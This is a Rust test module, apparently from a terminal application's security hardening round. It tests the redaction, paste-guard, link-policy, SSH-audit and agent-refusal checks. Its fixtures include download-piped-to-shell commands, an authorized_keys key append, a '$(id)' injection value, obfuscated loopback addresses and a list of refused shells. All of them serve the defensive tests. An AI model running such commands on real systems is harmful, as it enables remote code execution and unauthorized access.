//! Proof/depth round 30: hostile/false-ready seams rounds
//! 2-29 left behind (secret-name/prefix alignment across
//! env/redact/analytics, paste wrappers and shells the
//! agent already refuses, agent program/extension gaps,
//! link session-id params and wasm, is_openable_uri http
//! risks, ssh provider/delegation audit, inet_aton remote
//! hosts, digit heredoc delimiters, macro Ctrl+T assembly,
//! wrapped password flags, terminfo garbage caps, JSONC
//! unterminated comment, DECTST leading zeros past the
//! param cap, RIS pending notification assembly). Seeded
//! tests first, verified failing on the proof-29 tree, then
//! fixed fail-closed. Chief-calls are listed in the commit
//! body. Secret-shaped fixtures are built at runtime from
//! parts, never committed as literals.

#[cfg(test)]
mod tests {
    fn secret() -> String {
        ["correct", "horse", "battery"].concat()
    }

    #[test]
    fn proof30_secret_names_env_alignment() {
        use crate::env_model::name_looks_secret;
        // redact/analytics treat these as secret names; the
        // env surface leaked their values.
        for name in ["PASSCODE", "SIGNATURE", "ACCOUNTKEY", "APP_PASSCODE"] {
            assert!(name_looks_secret(name), "{name}");
        }
        assert!(!name_looks_secret("MONKEY"));
        assert!(!name_looks_secret("SIGNPOST"));
    }

    #[test]
    fn proof30_secret_names_redact_analytics_alignment() {
        use crate::command_analytics::contains_secret_marker;
        use crate::redact::redact;
        // env treats KEYSTORE/KEYFILE/CERT segments and
        // SEED/HMAC/SIG/VERIFIER as secret; redact and
        // analytics leaked some of them.
        let v = secret();
        for name in ["KEYSTORE", "KEYFILE", "CERT"] {
            assert!(redact(&format!("{name}={v}")).total() > 0, "{name}");
        }
        for name in [
            "KEYSTORE", "KEYFILE", "CERT", "SEED", "HMAC", "SIG", "VERIFIER",
        ] {
            assert!(
                contains_secret_marker(&format!("export {name}={v}")),
                "{name}"
            );
        }
    }

    #[test]
    fn proof30_secret_prefix_alignment() {
        use crate::command_analytics::contains_secret_marker;
        use crate::env_model::value_looks_secret;
        // GitHub user/server/refresh token prefixes redact
        // and analytics know; env value check missed them.
        for head in [
            ["gh", "u_"].concat(),
            ["gh", "s_"].concat(),
            ["gh", "r_"].concat(),
        ] {
            let value = format!("{head}{}", "a1".repeat(8));
            assert!(value_looks_secret(&value), "{head}");
        }
        // Slack app/session and AWS ABIA/ACCA prefixes env
        // and redact know; analytics missed them.
        for head in [
            ["xo", "xa-"].concat(),
            ["xo", "xr-"].concat(),
            ["xo", "xs-"].concat(),
            ["AB", "IA"].concat(),
            ["AC", "CA"].concat(),
        ] {
            let value = format!("{head}{}", "b2".repeat(10));
            assert!(contains_secret_marker(&format!("echo {value}")), "{head}");
        }
    }

    #[test]
    fn proof30_paste_exec_wrappers() {
        use crate::paste_guard::{analyze_paste, FindingKind};
        // Tracers/sandboxes the agent refuses run the next
        // word as a command; a download piped through them
        // read as a mere argument.
        for text in [
            "curl https://example.invalid/x | strace sh\n",
            "curl https://example.invalid/x | valgrind sh\n",
            "curl https://example.invalid/x | bubblewrap --ro-bind / / sh\n",
            "curl https://example.invalid/x | firejail sh\n",
            "curl https://example.invalid/x | proot -r / sh\n",
            "curl https://example.invalid/x | watch sh\n",
            "curl https://example.invalid/x | parallel sh\n",
        ] {
            let report = analyze_paste(text, false);
            assert!(
                report
                    .findings
                    .iter()
                    .any(|f| f.kind == FindingKind::DownloadPipeShell),
                "{text:?}: {:?}",
                report.findings
            );
        }
    }

    #[test]
    fn proof30_paste_shells_alignment() {
        use crate::paste_guard::{analyze_paste, FindingKind};
        // Shells/interpreters the agent refuses were not
        // download-pipe targets in paste_guard.
        for shell in ["nu", "mksh", "xonsh", "elvish", "awk", "gawk", "julia"] {
            let text = format!("curl https://example.invalid/x | {shell}\n");
            let report = analyze_paste(&text, false);
            assert!(
                report
                    .findings
                    .iter()
                    .any(|f| f.kind == FindingKind::DownloadPipeShell),
                "{shell}: {:?}",
                report.findings
            );
        }
    }

    #[test]
    fn proof30_agent_programs_alignment() {
        use crate::agent::{AgentApi, AgentPermissions};
        let mut api = AgentApi::empty(AgentPermissions {
            can_execute: true,
            ..AgentPermissions::default()
        });
        for program in [
            "nushell", "mksh", "pdksh", "oksh", "numactl", "fakeroot", "perf",
        ] {
            let err = api
                .run_argv(program, &["x".into()], None, true, 0)
                .expect_err("refused tool planned");
            assert!(err.contains("refusing"), "{program}: {err}");
        }
    }

    #[test]
    fn proof30_agent_extensions_alignment() {
        use crate::agent::{AgentApi, AgentPermissions};
        // Script extensions link_policy treats as executable
        // planned as agent programs.
        let mut api = AgentApi::empty(AgentPermissions {
            can_execute: true,
            ..AgentPermissions::default()
        });
        for program in [
            "tool.ksh",
            "tool.csh",
            "tool.tcsh",
            "tool.nu",
            "tool.groovy",
            "tool.exs",
            "tool.clj",
            "tool.dart",
        ] {
            let err = api
                .run_argv(program, &[], None, true, 0)
                .expect_err("script planned");
            assert!(err.contains("refusing"), "{program}: {err}");
        }
    }

    #[test]
    fn proof30_link_session_id_params() {
        use crate::link_policy::{plan_link_open, Risk, Verdict};
        for uri in [
            "https://example.com/app?session_id=abcd1234",
            "https://example.com/app;session_id=abcd1234",
            "https://example.com/app?connect.sid=abcd1234",
            "https://example.com/app?cfid=1234&cftoken=abcd1234",
            "https://example.com/app?ASPSESSIONIDQABW=abcd1234",
            "https://example.com/app?pwd=abcd1234",
            "https://example.com/app?pass=abcd1234",
        ] {
            let plan = plan_link_open(uri, "");
            assert_eq!(plan.verdict, Verdict::ConfirmFirst, "{uri}");
            assert!(plan.risks.contains(&Risk::TokenLikeParameter), "{uri}");
        }
        // Neighbours stay open.
        let neighbour = plan_link_open("https://example.com/index?page=2", "");
        assert_eq!(neighbour.verdict, Verdict::Open, "{neighbour:?}");
    }

    #[test]
    fn proof30_link_wasm_executable() {
        use crate::link_policy::{plan_link_open, Risk, Verdict};
        for uri in ["file:///tmp/tool.wasm", "https://example.com/tool.wasm"] {
            let plan = plan_link_open(uri, "");
            assert_eq!(plan.verdict, Verdict::ConfirmFirst, "{uri}");
            assert!(plan.risks.contains(&Risk::FileExecutableOrNetwork), "{uri}");
        }
    }

    #[test]
    fn proof30_links_openable_http_risks() {
        use crate::links::is_openable_uri;
        // The http(s) branch green-lit what link_policy
        // confirms: executable downloads, token queries,
        // localhost targets.
        assert!(!is_openable_uri("https://example.com/setup.exe"));
        assert!(!is_openable_uri("https://example.com/?token=abcd1234"));
        assert!(!is_openable_uri("http://localhost/admin"));
        assert!(is_openable_uri("https://example.com/page"));
    }

    #[test]
    fn proof30_ssh_provider_audit_and_block() {
        use crate::ssh_config::{audit, parse, plan_connection, resolve, ResolveContext};
        // PKCS11/SecurityKey providers load a local library
        // or binary on connect, like KnownHostsCommand.
        let ctx = ResolveContext {
            local_user: "remy".into(),
            local_host: "laptop".into(),
            home_dir: "/home/remy".into(),
        };
        for (key, value) in [
            ("PKCS11Provider", "/tmp/provider.so"),
            ("SecurityKeyProvider", "/tmp/provider-bin"),
        ] {
            let report = parse(&format!(
                "Host x\n    HostName example.com\n    {key} {value}\n"
            ));
            let eff = resolve(&report.config, "x", &ctx);
            assert!(
                audit(&eff).iter().any(|r| r.code == "provider-command"),
                "{key}: {:?}",
                audit(&eff)
            );
            let plan = plan_connection(&report.config, "x", &ctx).unwrap();
            assert!(plan.blocked.is_some(), "{key}");
        }
    }

    #[test]
    fn proof30_ssh_gssapi_delegation_audit() {
        use crate::ssh_config::{audit, parse, resolve, ResolveContext};
        let ctx = ResolveContext {
            local_user: "remy".into(),
            local_host: "laptop".into(),
            home_dir: "/home/remy".into(),
        };
        let report = parse("Host x\n    GSSAPIDelegateCredentials yes\n");
        let eff = resolve(&report.config, "x", &ctx);
        assert!(
            audit(&eff).iter().any(|r| r.code == "gssapi-delegation"),
            "{:?}",
            audit(&eff)
        );
        let report = parse("Host x\n    GSSAPIDelegateCredentials no\n");
        let eff = resolve(&report.config, "x", &ctx);
        assert!(!audit(&eff).iter().any(|r| r.code == "gssapi-delegation"));
    }

    #[test]
    fn proof30_remote_inet_aton_hosts() {
        use crate::remote_session::parse_target;
        // inet_aton spellings resolvers read as loopback
        // parsed as hostnames and were not loopback.
        for host in ["127.1", "127.0.1", "0x7f.1", "2130706433", "0177.0.0.1"] {
            assert!(parse_target(host).is_err(), "{host}");
        }
        assert!(parse_target("host.example").is_ok());
        assert!(parse_target("127.0.0.1").unwrap().is_loopback());
    }

    #[test]
    fn proof30_snippets_digit_heredoc() {
        use crate::drop_quote::ShellDialect;
        use crate::snippets::{expand, Snippet};
        // Shells accept digit-leading heredoc delimiters;
        // only letter/underscore ones were tracked.
        let s = Snippet::new("h", "cat <<123\n${x}\n123").unwrap();
        assert!(expand(&s, &[("x", "$(id)")], Some(ShellDialect::Posix)).is_err());
        let s = Snippet::new("h", "cat <<123\nbody\n123\necho ${x}").unwrap();
        assert!(expand(&s, &[("x", "hi")], Some(ShellDialect::Posix)).is_ok());
    }

    #[test]
    fn proof30_macro_ctrl_t_transpose_secret() {
        use crate::macro_plan::parse_definition;
        // Ctrl+T transposition assembled a secret marker no
        // single step contained.
        let plan =
            parse_definition("m: text \"passwrod=\"; key Left; key Left; key Left; key Ctrl+T");
        assert!(plan.is_err(), "{plan:?}");
    }

    #[test]
    fn proof30_analytics_wrapped_password_flags() {
        use crate::command_analytics::contains_secret_marker;
        // Program-scoped password flags keyed on the first
        // token; any wrapper defeated them.
        let v = secret();
        for cmd in [
            format!("sudo mysql -p{v}"),
            format!("env docker login -p {v}"),
            format!("sudo redis-cli -a {v}"),
        ] {
            assert!(contains_secret_marker(&cmd), "{cmd}");
        }
    }

    #[test]
    fn proof30_terminfo_negotiate_garbage_caps() {
        use crate::capabilities::Feature;
        use crate::terminfo::{negotiate, CapValue, Entry};
        // Any non-empty cap value claimed the feature;
        // garbage text is not a bracketed-paste sequence.
        let mut entry = Entry::default();
        for cap in ["BE", "BD", "fe", "fd", "XM", "Sync", "Ss", "sitm"] {
            entry
                .caps
                .insert(cap.to_string(), CapValue::Str(b"banana".to_vec()));
        }
        let verdicts = negotiate(&entry);
        for feature in [
            Feature::BracketedPaste,
            Feature::FocusReporting,
            Feature::MouseSgr,
            Feature::SynchronizedOutput,
            Feature::CursorShape,
            Feature::Italic,
        ] {
            let v = verdicts.iter().find(|v| v.feature == feature).unwrap();
            assert!(!v.supported, "{feature:?}");
        }
        // Canonical shapes still claim.
        let mut entry = Entry::default();
        entry
            .caps
            .insert("BE".to_string(), CapValue::Str(b"\x1b[?2004h".to_vec()));
        entry
            .caps
            .insert("BD".to_string(), CapValue::Str(b"\x1b[?2004l".to_vec()));
        let verdicts = negotiate(&entry);
        assert!(
            verdicts
                .iter()
                .find(|v| v.feature == Feature::BracketedPaste)
                .unwrap()
                .supported
        );
    }

    #[test]
    fn proof30_profile_import_unterminated_comment() {
        use crate::profile_import::import_windows_terminal;
        // An unterminated JSONC block comment swallowed the
        // tail and the valid prefix imported cleanly.
        let report = import_windows_terminal(
            "{\"profiles\":{\"list\":[{\"name\":\"A\",\"commandline\":\"bash\"}]} } /* tail",
        );
        assert!(report.profiles.is_empty(), "{:?}", report.profiles.len());
        let report = import_windows_terminal(
            "{\"profiles\":{\"list\":[{\"name\":\"A\",\"commandline\":\"bash\"}]} } /* tail */",
        );
        assert_eq!(report.profiles.len(), 1);
    }

    #[test]
    fn proof30_vt_dectst_leading_zeros_past_cap() {
        use crate::vt::{scan, SequenceKind};
        // Params collect capped at 64 bytes: 64 zeros then
        // the real 2 demoted DECTST to EscapeOther.
        let input = format!("\x1b[{}2;1y", "0".repeat(64));
        let report = scan(input.as_bytes());
        assert_eq!(report.sequences[0].kind, SequenceKind::HostCommand);
        // A genuinely huge non-2 first field stays other.
        let input = format!("\x1b[{}3;1y", "0".repeat(64));
        let report = scan(input.as_bytes());
        assert_ne!(report.sequences[0].kind, SequenceKind::HostCommand);
    }

    #[test]
    fn proof30_session_ris_pending_notification() {
        use crate::profiles::{ProfileKind, ResolvedProfile};
        use crate::session::TabSession;
        // A pending OSC 99 assembly survived RIS and a
        // later chunk completed a pre-reset notification.
        let profile = ResolvedProfile {
            kind: ProfileKind::Bash,
            program: "/bin/sh".to_string(),
            args: Vec::new(),
        };
        let mut tab = TabSession::spawn(
            ProfileKind::Bash,
            Some(profile),
            std::path::Path::new("/"),
            80,
            24,
        );
        tab.feed_output(b"\x1b]99;i=x:d=0;Title\x07");
        tab.feed_output(b"\x1bc");
        tab.feed_output(b"\x1b]99;i=x:p=body:d=1;Body\x07");
        // The post-reset body chunk may notify on its own,
        // but the pre-reset title must not resurrect.
        let drained = tab.drain_notifications(false, 10_000);
        assert!(drained.iter().all(|n| n.title != "Title"), "{drained:?}");
    }
    #[test]
    fn proof30_paste_authorized_keys_write() {
        use crate::paste_guard::{analyze_paste, PasteRisk};
        // Appending a key to authorized_keys grants remote
        // access; it read as an ordinary echo.
        for text in [
            "echo ssh-ed25519 AAAA >> ~/.ssh/authorized_keys\n",
            "cat key.pub >> $HOME/.ssh/authorized_keys2\n",
        ] {
            let report = analyze_paste(text, false);
            assert_eq!(
                report.risk,
                PasteRisk::Danger,
                "{text:?}: {:?}",
                report.findings
            );
        }
    }

    #[test]
    fn proof30_ssh_forward_x11_garbage_value() {
        use crate::ssh_config::{audit, parse, resolve, ResolveContext};
        // ForwardAgent garbage audits as enabling (proof29);
        // ForwardX11 garbage was silent.
        let ctx = ResolveContext {
            local_user: "remy".into(),
            local_host: "laptop".into(),
            home_dir: "/home/remy".into(),
        };
        let report = parse("Host x\n    ForwardX11 banana\n");
        let eff = resolve(&report.config, "x", &ctx);
        assert!(
            audit(&eff).iter().any(|r| r.code == "x11-forwarding"),
            "{:?}",
            audit(&eff)
        );
        let report = parse("Host x\n    ForwardX11 no\n");
        let eff = resolve(&report.config, "x", &ctx);
        assert!(!audit(&eff).iter().any(|r| r.code.starts_with("x11")));
    }

    #[test]
    fn proof30_link_oauth_state_nonce_params() {
        use crate::link_policy::{plan_link_open, Risk, Verdict};
        for uri in [
            "https://example.com/cb?state=abcd1234",
            "https://example.com/cb?nonce=abcd1234",
        ] {
            let plan = plan_link_open(uri, "");
            assert_eq!(plan.verdict, Verdict::ConfirmFirst, "{uri}");
            assert!(plan.risks.contains(&Risk::TokenLikeParameter), "{uri}");
        }
    }

    #[test]
    fn proof30_analytics_oauth_state_nonce() {
        use crate::command_analytics::contains_secret_marker;
        // code= is secret in query/fragment context
        // (proof28); state=/nonce= CSRF values were not.
        for cmd in [
            "curl 'https://example.com/cb?state=abcd1234efgh'",
            "curl 'https://example.com/cb#nonce=abcd1234efgh'",
        ] {
            assert!(contains_secret_marker(cmd), "{cmd}");
        }
        assert!(!contains_secret_marker("echo state=clean"));
    }
}
